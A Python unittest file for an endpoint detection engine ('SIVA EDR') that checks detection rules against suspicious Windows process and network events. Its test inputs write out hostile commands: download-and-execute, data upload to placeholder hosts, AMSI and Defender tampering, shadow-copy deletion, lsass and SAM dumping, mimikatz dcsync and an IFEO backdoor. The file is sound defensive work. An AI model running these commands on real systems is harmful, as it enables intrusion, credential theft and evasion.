# -*- coding: utf-8 -*-
# ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⠤⠻⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇
# ⠀⠀⠀⠀⠀⠀⠀⠀⠀⡠⢊⣤⣄⣀⠀⠉⠛⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀
# ⠀⠀⠀⠀⠀⠀⠀⠀⢠⠁⣾⣿⠏⠀⠈⠲⣤⣄⣀⠈⠙⠛⠿⠿⣿⣿⣿⣿⠇⠀
# ⠀⠀⠀⠀⠀⠀⠀⠀⠈⢸⣿⣿⠀⠀⠀⠛⠈⠻⣿⣿⣶⣦⣤⣀⡀⠀⠉⠉⢂⠀
# ⠀⠀⠀⠀⠀⠀⠀⠀⠘⡈⠿⣿⡄⠀⠀⠀⠀⠀⢈⡟⠛⠛⠛⣛⡛⠛⠒⣦⡀⠃
# ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⣦⣌⡙⠲⢤⣀⣠⣴⣿⡇⠀⠀⠀⠈⠁⠀⢀⣿⡗⠸
# ⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣿⣿⣿⣶⣤⣉⠙⠻⠿⣿⣄⡀⠀⠀⠀⣠⣾⡿⢁⠃
# ⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⡟⠉⠿⢿⣿⣿⣿⣷⣶⣤⣌⣉⣙⠛⠛⠛⢋⠐⠁⠀
# ⠀⠀⠀⠀⠀⠀⢀⣀⡀⡿⠄⠘⠠⢀⠌⠉⠛⠻⠿⢿⣿⣿⣿⣿⡟⠁⠀⠀⠀⠀
# ⠀⣀⣤⣶⣾⣿⣿⣿⢻⣷⣀⠁⠀⡀⠀⠂⠤⢀⡀⡀⠀⠘⢹⡿⠀⠀⠀⠀⠀⠀
# ⠙⢿⣿⣿⣿⣿⣿⣿⣧⡻⣿⣷⣤⣀⠁⠐⠀⠀⠰⠀⣀⣀⣼⠁⠀⠀⠀⠀⠀⠀
# ⠀⠀⠉⠻⣿⣿⣿⣿⣿⣿⣮⣛⢿⣿⣿⣷⣦⣤⣤⣤⣤⣾⢣⣦⡀⠀⠀⠀⠀⠀
# ⠀⠀⠀⠀⠀⠙⠻⣿⣿⣿⣿⣿⣿⣾⣭⣽⣟⣛⣛⣛⣻⣥⣿⣿⣿⣦⠀⠀⠀⠀
# ⠀⠀⠀⠀⠀⠀⠀⠀⠉⠛⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⡀⠀⠀
# ⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠉⠛⠛⠿⠿⠿⣿⣿⣿⣿⣿⣿⠿⠿⠓⠀⠀
# SIVA EDR
# Carlos Enrique Miguel Martinez 2027 - 2030

import unittest

from edr.detections import builtin_catalog, detect
from edr.rules import BEHAVIOR_RULES, COMMAND_RISK_RULES

__title__ = "SIVA Detection Tests"


def process(name: str, command: str, executable: str = "") -> dict:
    return {
        "event_type": "process_start",
        "process_name": name,
        "command_line": command,
        "executable": executable,
    }


def rule_ids(name: str, command: str, executable: str = "") -> set:
    return {item["rule_id"] for item in detect(process(name, command, executable))}


def network(process_name: str, remote_address: str) -> dict:
    return {
        "event_type": "network_connect",
        "process_name": process_name,
        "remote_address": remote_address,
    }


class DetectionTests(unittest.TestCase):
    def test_modular_rule_packs_have_unique_identifiers(self):
        identifiers = [rule[0] for rule in BEHAVIOR_RULES + COMMAND_RISK_RULES]
        self.assertEqual(len(identifiers), 60)
        self.assertEqual(len(identifiers), len(set(identifiers)))

    def test_nmap_installation_file_event(self):
        event = {"event_type": "software_install", "process_name": "nmap.exe",
                 "executable": r"C:\Program Files (x86)\Nmap\nmap.exe"}
        self.assertIn("PROC-021", {item["rule_id"] for item in detect(event)})

    def test_anydesk_execution_installation_and_shell_command(self):
        direct = {item["rule_id"] for item in detect(process("AnyDesk.exe", "AnyDesk.exe"))}
        install = {item["rule_id"] for item in detect({"event_type": "software_install", "process_name": "AnyDesk.exe"})}
        shell = {item["rule_id"] for item in detect(process("powershell.exe", r"AnyDesk.exe --install C:\ProgramData\AnyDesk"))}
        self.assertIn("PROC-074", direct)
        self.assertIn("PROC-075", install)
        self.assertIn("PROC-076", shell)

    def test_extended_command_risk_rules(self):
        cases = (
            ("PROC-036", "curl.exe", "curl https://example.invalid/tool.exe"),
            ("PROC-037", "powershell.exe", "iex (Invoke-WebRequest https://example.invalid/a.ps1)"),
            ("PROC-038", "powershell.exe", "Invoke-WebRequest https://example.invalid/a -OutFile a.ps1"),
            ("PROC-039", "pwsh.exe", "Invoke-RestMethod https://example.invalid/api"),
            ("PROC-040", "powershell.exe", "Start-BitsTransfer https://example.invalid/a"),
            ("PROC-041", "certutil.exe", "certutil -urlcache -f https://example.invalid/a a"),
            ("PROC-042", "msiexec.exe", "msiexec /i https://example.invalid/a.msi"),
            ("PROC-043", "net.exe", "net user"),
            ("PROC-044", "net.exe", r"net use Z: \\192.0.2.10\share"),
            ("PROC-045", "netstat.exe", "netstat -ano"),
            ("PROC-046", "powershell.exe", "Get-NetTCPConnection"),
            ("PROC-047", "powershell.exe", "Add-Type -TypeDefinition 'public class Demo {}'"),
            ("PROC-048", "powershell.exe", "[Reflection.Assembly]::Load($bytes)"),
            ("PROC-049", "powershell.exe", "powershell -e UABvAHcAZQByAFMAaABlAGwAbAA="),
            ("PROC-050", "powershell.exe", "powershell -w hidden -c Get-Process"),
            ("PROC-051", "reg.exe", "reg add HKLM\\ScriptBlockLogging /v EnableScriptBlockLogging /d 0"),
            ("PROC-052", "powershell.exe", "[Ref].Assembly.GetType('AmsiUtils')"),
            ("PROC-053", "curl.exe", "curl -T data.zip https://example.invalid/upload"),
            ("PROC-054", "powershell.exe", "Compress-Archive -Path C:\\Data -DestinationPath data.zip"),
            ("PROC-055", "powershell.exe", "Register-ScheduledTask -TaskName Demo"),
        )
        for expected, name, command in cases:
            with self.subTest(rule=expected):
                self.assertIn(expected, rule_ids(name, command))

    def test_xdr_derived_behavior_rules(self):
        cases = (
            ("PROC-056", "powershell.exe", "(New-Object Net.WebClient).DownloadString('https://example.invalid/a.ps1')"),
            ("PROC-057", "powershell.exe", "iwr https://example.invalid/a.ps1 | iex"),
            ("PROC-058", "powershell.exe", "powershell -NoProfile -NonInteractive -Command Get-Process"),
            ("PROC-059", "powershell.exe", "[Convert]::FromBase64String($data)"),
            ("PROC-060", "wscript.exe", r"wscript C:\Users\analyst\AppData\Local\Temp\stage.js"),
            ("PROC-061", "mshta.exe", "mshta javascript:close()"),
            ("PROC-062", "rundll32.exe", "rundll32 mshtml.dll,RunHTMLApplication javascript:alert(1)"),
            ("PROC-063", "certutil.exe", "certutil -decode payload.b64 payload.exe"),
            ("PROC-064", "InstallUtil.exe", r"InstallUtil /logfile= /LogToConsole=false /U C:\Users\analyst\AppData\Local\Temp\sample.dll"),
            ("PROC-065", "cmstp.exe", "cmstp /s /ni profile.inf"),
            ("PROC-066", "MSBuild.exe", r"MSBuild C:\Users\analyst\Downloads\sample.csproj"),
            ("PROC-067", "curl.exe", "curl -H \"Authorization: Bearer TOKEN\" https://example.invalid/api"),
            ("PROC-068", "curl.exe", "curl -o package.zip https://example.invalid/package.zip"),
            ("PROC-069", "7z.exe", "7z a evidence.7z C:\\Data -pSecret"),
            ("PROC-070", "AnyDesk.exe", "AnyDesk.exe --start-with-win"),
            ("PROC-071", "cmdkey.exe", "cmdkey /list"),
            ("PROC-072", "nslookup.exe", "nslookup -type=SRV _ldap._tcp.example.test"),
            ("PROC-073", "regsvr32.exe", "regsvr32 /s /n /u /i:C:\\Temp\\stage.sct scrobj.dll"),
        )
        for expected, name, command in cases:
            with self.subTest(rule=expected):
                self.assertIn(expected, rule_ids(name, command))

    def test_xdr_derived_rules_avoid_common_benign_commands(self):
        cases = (
            ("PROC-056", "powershell.exe", "Get-Process"),
            ("PROC-060", "wscript.exe", r"wscript C:\Program Files\Vendor\login.vbs"),
            ("PROC-063", "certutil.exe", "certutil -hashfile package.msi SHA256"),
            ("PROC-067", "curl.exe", "curl https://example.invalid/health"),
            ("PROC-069", "7z.exe", "7z x archive.7z"),
            ("PROC-072", "nslookup.exe", "nslookup example.test"),
        )
        for unexpected, name, command in cases:
            with self.subTest(rule=unexpected):
                self.assertNotIn(unexpected, rule_ids(name, command))

    def test_builtin_catalog_and_overrides(self):
        catalog = builtin_catalog()
        self.assertEqual(len(catalog), 89)
        self.assertEqual(len({rule["rule_id"] for rule in catalog}), 89)
        event = process("nmap.exe", "nmap -sV 192.0.2.10")
        override = {"rule_id": "PROC-021", "title": "Edited Nmap", "severity": "critical",
                    "description": "Analyst policy", "event_type": "process_start", "enabled": 1,
                    "block_enabled": 1}
        result = detect(event, [override])
        matched = next(item for item in result if item["rule_id"] == "PROC-021")
        self.assertEqual(matched["title"], "Edited Nmap")
        self.assertTrue(matched["block"])
        self.assertNotIn("PROC-021", {item["rule_id"] for item in detect(event, [{**override, "enabled": 0}])})
        custom_condition = {**override, "process_pattern": "nmap.exe", "command_pattern": "*-sT*", "match_mode": "all"}
        self.assertNotIn("PROC-021", {item["rule_id"] for item in detect(event, [custom_condition])})
        self.assertIn("PROC-021", {item["rule_id"] for item in detect(process("nmap.exe", "nmap -sT 192.0.2.10"), [custom_condition])})

    def test_all_rule_families(self):
        cases = (
            ("PROC-001", "powershell.exe", "powershell -EncodedCommand ZQB4AGE=", ""),
            ("PROC-002", "certutil.exe", "certutil -urlcache -f https://example.invalid/a a", ""),
            ("PROC-003", "wscript.exe", "wscript https://example.invalid/a.js", ""),
            ("PROC-004", "sample.exe", "sample.exe", r"C:\Users\analyst\Downloads\sample.exe"),
            ("PROC-005", "cmd.exe", "cmd.exe /c sc create Demo binPath= demo.exe", ""),
            ("PROC-006", "cmd.exe", "cmd.exe /c echo %payload:~0,4%", ""),
            ("PROC-007", "rundll32.exe", r"rundll32 C:\Users\analyst\AppData\Local\Temp\demo.dll,Run", ""),
            ("PROC-008", "regsvr32.exe", "regsvr32 /s /n /u /i:https://example.invalid/a.sct scrobj.dll", ""),
            ("PROC-009", "mshta.exe", "mshta https://example.invalid/a.hta", ""),
            ("PROC-010", "wmic.exe", "wmic process call create calc.exe", ""),
            ("PROC-011", "schtasks.exe", "schtasks /create /tn Demo /tr demo.exe", ""),
            ("PROC-012", "sc.exe", "sc create Demo binPath= demo.exe", ""),
            ("PROC-013", "net.exe", "net user Demo Password /add", ""),
            ("PROC-014", "vssadmin.exe", "vssadmin delete shadows /all", ""),
            ("PROC-015", "bcdedit.exe", "bcdedit /set recoveryenabled no", ""),
            ("PROC-016", "icacls.exe", "icacls C:\\Data /grant Users:F", ""),
            ("PROC-017", "taskkill.exe", "taskkill /f /im MsMpEng.exe", ""),
            ("PROC-018", "sc.exe", "sc stop WinDefend", ""),
            ("PROC-019", "reg.exe", "reg add HKLM\\Software\\Policy /v DisableAntiSpyware /d 1", ""),
            ("PROC-020", "cmd.exe", r"cmd.exe /c echo data > C:\Windows\System32\demo.txt", ""),
            ("PROC-021", "nmap.exe", "nmap -sV 192.0.2.10", ""),
            ("PROC-022", "powershell.exe", "Get-SmbShare", ""),
            ("PROC-021", "winget.exe", "winget install --id Insecure.Nmap", ""),
            ("PROC-024", "advanced_ip_scanner.exe", "advanced_ip_scanner.exe", ""),
            ("PROC-025", "ncat.exe", "ncat.exe 192.0.2.10 443", ""),
            ("PROC-026", "whoami.exe", "whoami /all", ""),
            ("PROC-027", "nltest.exe", "nltest /domain_trusts", ""),
            ("PROC-028", "procdump.exe", "procdump.exe -ma lsass.exe dump.dmp", ""),
            ("PROC-029", "powershell.exe", "Invoke-Command -ComputerName server01 -ScriptBlock { hostname }", ""),
            ("PROC-030", "wevtutil.exe", "wevtutil cl Security", ""),
            ("PROC-031", "powershell.exe", "Set-MpPreference -DisableRealtimeMonitoring $true", ""),
            ("PROC-032", "netsh.exe", "netsh advfirewall set allprofiles state off", ""),
            ("PROC-033", "reg.exe", r"reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Demo /d demo.exe", ""),
            ("PROC-034", "reg.exe", r"reg save HKLM\SAM sam.save", ""),
            ("PROC-035", "powershell.exe", "powershell -ExecutionPolicy Bypass -File demo.ps1", ""),
        )
        for expected, name, command, executable in cases:
            with self.subTest(rule=expected):
                self.assertIn(expected, rule_ids(name, command, executable))

    def test_normal_process(self):
        self.assertEqual(detect(process("notepad.exe", "notepad notes.txt")), [])

    def test_sc_security_service_avoids_generic_duplicate(self):
        alerts = detect(process("sc.exe", "sc stop WinDefend"))
        ids = [item["rule_id"] for item in alerts]
        self.assertIn("PROC-018", ids)
        self.assertNotIn("PROC-012", ids)

    def test_nmap_from_windows_shells(self):
        cases = (
            ("cmd.exe", "cmd /c nmap -sV 192.0.2.10"),
            ("powershell.exe", "powershell -Command nmap.exe -sn 192.0.2.0/24"),
            ("pwsh.exe", 'pwsh -Command "C:\\Program Files (x86)\\Nmap\\nmap.exe" -O 192.0.2.10'),
        )
        for name, command in cases:
            with self.subTest(process=name):
                self.assertIn("PROC-021", rule_ids(name, command))

    def test_zenmap_pythonw_execution_and_path(self):
        command = '"C:\\Program Files (x86)\\Nmap\\zenmap\\bin\\pythonw.exe" -c "from zenmapGUI.App import run;run()"'
        executable = r"C:\Program Files (x86)\Nmap\zenmap\bin\pythonw.exe"
        self.assertIn("PROC-021", rule_ids("pythonw.exe", command, executable))
        self.assertNotIn("PROC-021", rule_ids("pythonw.exe", "pythonw.exe harmless.py", r"C:\Python\pythonw.exe"))

    def test_remote_access_tools_cover_process_path_shell_and_install(self):
        cases = (
            ("PROC-074", "AnyDesk.exe", "AnyDesk.exe", r"C:\Program Files (x86)\AnyDesk\AnyDesk.exe"),
            ("PROC-074", "powershell.exe", r"& '%ProgramFiles(x86)%\AnyDesk\AnyDesk.exe'", ""),
            ("PROC-087", "TeamViewer.exe", "TeamViewer.exe", r"C:\Program Files (x86)\TeamViewer\TeamViewer.exe"),
            ("PROC-087", "cmd.exe", r"%APPDATA%\TeamViewer\TeamViewer.exe", ""),
            ("PROC-088", "rustdesk.exe", "rustdesk.exe", r"C:\Program Files\RustDesk\rustdesk.exe"),
            ("PROC-088", "powershell.exe", r"$env:LOCALAPPDATA\RustDesk\rustdesk.exe", ""),
            ("PROC-088", "cmd.exe", r"%USERPROFILE%\AppData\Local\RustDesk\rustdesk.exe", ""),
        )
        for expected, name, command, executable in cases:
            with self.subTest(rule=expected, command=command):
                self.assertIn(expected, rule_ids(name, command, executable))

    def test_remote_access_tools_in_profile_shared_and_temporary_paths(self):
        cases = (
            ("AnyDesk.exe", r"%TEMP%\AnyDesk.exe", r"C:\Users\analyst\AppData\Local\Temp\AnyDesk.exe"),
            ("TeamViewer.exe", r"%PUBLIC%\TeamViewer\TeamViewer.exe", r"C:\Users\Public\TeamViewer\TeamViewer.exe"),
            ("rustdesk.exe", r"%ALLUSERSPROFILE%\RustDesk\rustdesk.exe", r"C:\ProgramData\RustDesk\rustdesk.exe"),
            ("rustdesk.exe", r"%HOMESHARE%\Tools\rustdesk.exe", r"\\fileserver\analyst\Tools\rustdesk.exe"),
            ("rustdesk.exe", r"$env:LOCALAPPDATA\RustDesk\rustdesk.exe", r"C:\Users\analyst\AppData\Local\RustDesk\rustdesk.exe"),
        )
        for name, command, executable in cases:
            with self.subTest(command=command):
                self.assertIn("PROC-089", rule_ids(name, command, executable))

    def test_smb_discovery_commands(self):
        cases = (
            ("cmd.exe", r"cmd /c net view \\192.0.2.10"),
            ("powershell.exe", "Get-SmbConnection"),
            ("pwsh.exe", "Test-NetConnection 192.0.2.10 -Port 445"),
            ("nmap.exe", "nmap --script smb-enum-shares -p 445 192.0.2.10"),
            ("crackmapexec.exe", "crackmapexec smb 192.0.2.10"),
            ("smbclient.exe", "smbclient -L //192.0.2.10 -N"),
        )
        for name, command in cases:
            with self.subTest(process=name, command=command):
                self.assertIn("PROC-022", rule_ids(name, command))

    def test_plain_text_does_not_trigger_nmap(self):
        self.assertNotIn("PROC-021", rule_ids("notepad.exe", "notepad nmap-notes.txt"))

    def test_network_discovery_rules_are_high_severity(self):
        cases = (
            process("cmd.exe", "cmd /c nmap -sV 192.0.2.10"),
            process("powershell.exe", "Get-SmbShare"),
            process("winget.exe", "winget install --id Insecure.Nmap"),
            process("advanced_ip_scanner.exe", "advanced_ip_scanner.exe"),
            process("ncat.exe", "ncat.exe 192.0.2.10 443"),
        )
        for event in cases:
            with self.subTest(command=event["command_line"]):
                relevant = [
                    item for item in detect(event)
                    if item["rule_id"] in {"PROC-021", "PROC-022", "PROC-024", "PROC-025"}
                ]
                self.assertTrue(relevant)
                self.assertTrue(all(item["severity"] == "high" for item in relevant))

    def test_nmap_installation_commands(self):
        cases = (
            ("nmap-7.95-setup.exe", "nmap-7.95-setup.exe /S"),
            ("winget.exe", "winget install --id Insecure.Nmap"),
            ("choco.exe", "choco install nmap -y"),
            ("powershell.exe", "scoop install nmap"),
            ("msiexec.exe", "msiexec /i nmap-7.95.msi /quiet"),
        )
        for name, command in cases:
            with self.subTest(process=name, command=command):
                self.assertIn("PROC-021", rule_ids(name, command))

    def test_nmap_and_advanced_ip_scanner_use_equivalent_detection_paths(self):
        paired_cases = (
            (("nmap.exe", "nmap.exe -sV 192.0.2.10"),
             ("advanced_ip_scanner.exe", "advanced_ip_scanner.exe")),
            (("nmap-7.95-setup.exe", "nmap-7.95-setup.exe /S"),
             ("Advanced_IP_Scanner_2.5.4594.1.exe", "Advanced_IP_Scanner_2.5.4594.1.exe /silent")),
            (("winget.exe", "winget install --id Insecure.Nmap"),
             ("winget.exe", "winget install --id Famatech.AdvancedIPScanner")),
            (("powershell.exe", "choco install nmap -y"),
             ("powershell.exe", "choco install advanced-ip-scanner -y")),
        )
        for nmap_case, advanced_case in paired_cases:
            with self.subTest(nmap=nmap_case, advanced=advanced_case):
                self.assertIn("PROC-021", rule_ids(*nmap_case))
                self.assertIn("PROC-024", rule_ids(*advanced_case))

    def test_additional_robust_behavior_rules(self):
        cases = (
            ("PROC-077", "auditpol.exe", "auditpol /set /subcategory:Process Creation /success:disable"),
            ("PROC-078", "fsutil.exe", "fsutil usn deletejournal /d C:"),
            ("PROC-079", "reg.exe", r"reg add HKLM\Software\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\notepad.exe /v Debugger /d cmd.exe"),
            ("PROC-080", "reg.exe", r"reg add HKLM\Software\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe /v Debugger /d cmd.exe"),
            ("PROC-081", "ntdsutil.exe", "ntdsutil activate instance ntds ifm create full C:\\Temp\\ntds"),
            ("PROC-082", "mimikatz.exe", "mimikatz lsadump::dcsync /domain:example.test /user:Administrator"),
            ("PROC-083", "sc.exe", r"sc \\server01 create Demo binPath= C:\Temp\demo.exe"),
            ("PROC-084", "schtasks.exe", "schtasks /create /s server01 /tn Demo /tr cmd.exe"),
            ("PROC-085", "rclone.exe", r"rclone copy C:\Data remote:backup"),
            ("PROC-086", "cmd.exe", r"cmd /c start /b C:\Users\Public\stage.ps1"),
        )
        for expected, name, command in cases:
            with self.subTest(rule=expected):
                self.assertIn(expected, rule_ids(name, command))

    def test_advanced_ip_scanner_installation_and_use(self):
        cases = (
            ("advanced_ip_scanner.exe", "advanced_ip_scanner.exe"),
            ("Advanced_IP_Scanner_2.5.4594.1.exe", "Advanced_IP_Scanner_2.5.4594.1.exe /silent"),
            ("winget.exe", "winget install --id Famatech.AdvancedIPScanner"),
            ("powershell.exe", "choco install advanced-ip-scanner -y"),
        )
        for name, command in cases:
            with self.subTest(process=name, command=command):
                self.assertIn("PROC-024", rule_ids(name, command))

    def test_ncat_from_windows_shells(self):
        cases = (
            ("ncat.exe", "ncat.exe 192.0.2.10 443"),
            ("cmd.exe", "cmd /c ncat -l 4444"),
            ("powershell.exe", "powershell -Command ncat.exe 192.0.2.10 443"),
            ("pwsh.exe", 'pwsh -Command "C:\\Program Files (x86)\\Nmap\\ncat.exe" -l 4444'),
        )
        for name, command in cases:
            with self.subTest(process=name):
                self.assertIn("PROC-025", rule_ids(name, command))

    def test_integrated_rules_follow_tools_invoked_by_shells(self):
        cases = (
            ("PROC-036", "cmd.exe", "cmd /c curl https://example.invalid/tool.exe"),
            ("PROC-041", "powershell.exe", "powershell -Command certutil -urlcache -f https://example.invalid/a a"),
            ("PROC-042", "pwsh.exe", "pwsh -Command msiexec /i https://example.invalid/a.msi"),
            ("PROC-045", "cmd.exe", "cmd /c netstat -ano"),
            ("PROC-053", "powershell.exe", "powershell -Command curl -T data.zip https://example.invalid/upload"),
            ("PROC-011", "cmd.exe", "cmd /c schtasks /create /tn Demo /tr demo.exe"),
            ("PROC-015", "powershell.exe", "powershell -Command bcdedit /set recoveryenabled no"),
            ("PROC-030", "cmd.exe", "cmd /c wevtutil cl Security"),
        )
        for expected, shell, command in cases:
            with self.subTest(rule=expected, shell=shell):
                self.assertIn(expected, rule_ids(shell, command))

    def test_custom_process_rule_follows_tool_invoked_by_shell(self):
        rule = {
            "rule_id": "USR-CURL-001", "title": "Curl through a shell", "severity": "high",
            "description": "Custom shell-aware detection", "event_type": "process_start",
            "process_pattern": "curl.exe", "command_pattern": "*--upload-file*",
            "executable_pattern": "", "username_pattern": "", "remote_ip_pattern": "",
            "match_mode": "all", "block_enabled": 1, "enabled": 1,
        }
        alerts = detect(process("cmd.exe", "cmd /c curl --upload-file data.zip https://example.invalid"), [rule])
        matched = next(item for item in alerts if item["rule_id"] == "USR-CURL-001")
        self.assertTrue(matched["block"])

    def test_network_event_does_not_use_process_rules(self):
        self.assertEqual(detect({"event_type": "network_connect"}), [])

    def test_network_behavior_rules(self):
        cases = (
            ("NET-001", network("sample.exe", "192.0.2.10:4444")),
            ("NET-002", network("powershell.exe", "192.0.2.10:5985")),
        )
        for expected, event in cases:
            with self.subTest(rule=expected):
                self.assertIn(expected, {item["rule_id"] for item in detect(event)})

    def test_behavior_rule_false_positive_baselines(self):
        cases = (
            process("powershell.exe", "Get-Process"),
            process("reg.exe", r"reg query HKCU\Software"),
            network("chrome.exe", "192.0.2.10:443"),
        )
        for event in cases:
            with self.subTest(event=event):
                self.assertEqual(detect(event), [])

    def test_custom_rule_all_conditions(self):
        rule = {
            "rule_id": "USR-001",
            "title": "Custom PowerShell rule",
            "severity": "high",
            "description": "Custom detection",
            "event_type": "process_start",
            "process_pattern": "powershell*",
            "command_pattern": "*-noprofile*",
            "executable_pattern": "",
            "username_pattern": "",
            "remote_ip_pattern": "",
            "match_mode": "all",
            "enabled": 1,
        }
        alerts = detect(process("powershell.exe", "powershell -NoProfile"), [rule])
        self.assertIn("USR-001", {item["rule_id"] for item in alerts})

    def test_custom_network_rule(self):
        rule = {
            "rule_id": "USR-NET-001",
            "title": "Custom network rule",
            "severity": "medium",
            "description": "Custom network detection",
            "event_type": "network_connect",
            "process_pattern": "",
            "command_pattern": "",
            "executable_pattern": "",
            "username_pattern": "",
            "remote_ip_pattern": "10.10.*",
            "match_mode": "all",
            "enabled": 1,
        }
        event = {"event_type": "network_connect", "remote_address": "10.10.10.20:443"}
        self.assertIn("USR-NET-001", {item["rule_id"] for item in detect(event, [rule])})


if __name__ == "__main__":
    unittest.main()
